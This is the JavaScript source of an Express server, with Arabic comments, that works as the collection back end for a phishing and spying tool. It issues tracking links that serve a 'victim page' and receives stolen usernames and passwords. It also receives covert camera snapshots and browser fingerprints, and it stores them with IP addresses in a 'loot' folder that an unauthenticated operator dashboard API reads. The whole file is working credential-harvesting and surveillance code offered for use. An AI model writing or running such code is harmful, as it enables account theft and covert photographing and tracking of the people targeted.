const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;
const LOOT = path.join(__dirname, 'loot');
if (!fs.existsSync(LOOT)) fs.mkdirSync(LOOT);

app.use(express.json({ limit: '25mb' }));
app.use(express.urlencoded({ extended: true, limit: '25mb' }));
app.use(express.static(path.join(__dirname, 'public')));

let links = [];
let hits = [];

const load = () => {
  try {
    if (fs.existsSync(path.join(LOOT, 'links.json'))) links = JSON.parse(fs.readFileSync(path.join(LOOT, 'links.json'), 'utf8'));
    if (fs.existsSync(path.join(LOOT, 'hits.json'))) hits = JSON.parse(fs.readFileSync(path.join(LOOT, 'hits.json'), 'utf8'));
  } catch (_) {}
};
load();

const save = () => {
  fs.writeFileSync(path.join(LOOT, 'links.json'), JSON.stringify(links, null, 2));
  fs.writeFileSync(path.join(LOOT, 'hits.json'), JSON.stringify(hits, null, 2));
};

// إنشاء رابط
app.post('/api/links', (req, res) => {
  const id = crypto.randomBytes(4).toString('hex');
  const link = { id, createdAt: Date.now(), hits: 0 };
  links.push(link);
  save();
  res.json({ ok: true, link });
});

// حذف رابط
app.delete('/api/links/:id', (req, res) => {
  links = links.filter(l => l.id !== req.params.id);
  hits = hits.filter(h => h.linkId !== req.params.id);
  save();
  res.json({ ok: true });
});

// قراءة البيانات
app.get('/api/data', (req, res) => {
  const since = parseInt(req.query.since || '0', 10);
  res.json({
    links,
    hits: hits.filter(h => h.time > since),
    serverTime: Date.now(),
  });
});

// صفحة الضحية ترسل بيانات الدخول
app.post('/api/hit/login', (req, res) => {
  const { link, username, password } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const hit = {
    id: crypto.randomBytes(6).toString('hex'),
    linkId: link || 'unknown',
    type: 'cred',
    time: Date.now(),
    ip,
    userAgent: req.headers['user-agent'],
    username,
    password,
  };
  hits.push(hit);
  const l = links.find(x => x.id === link);
  if (l) l.hits++;
  save();
  res.json({ ok: true });
});

// صفحة الضحية ترسل صورة الكاميرا + البصمة
app.post('/api/hit/snap', (req, res) => {
  const { link, image, fingerprint } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  let imageFile = null;
  if (image && image.startsWith('data:image')) {
    imageFile = `snap-${Date.now()}-${crypto.randomBytes(3).toString('hex')}.jpg`;
    const b64 = image.replace(/^data:image\/\w+;base64,/, '');
    fs.writeFileSync(path.join(LOOT, imageFile), Buffer.from(b64, 'base64'));
  }
  const hit = {
    id: crypto.randomBytes(6).toString('hex'),
    linkId: link || 'unknown',
    type: 'snap',
    time: Date.now(),
    ip,
    userAgent: req.headers['user-agent'],
    fingerprint,
    imageFile,
  };
  hits.push(hit);
  save();
  res.json({ ok: true });
});

// تقديم الصور
app.get('/api/img/:file', (req, res) => {
  const f = path.basename(req.params.file);
  const p = path.join(LOOT, f);
  if (fs.existsSync(p)) res.sendFile(p);
  else res.status(404).send('not found');
});

// صفحة الضحية لكل رابط
app.get('/l/:id', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => console.log('relay on', PORT));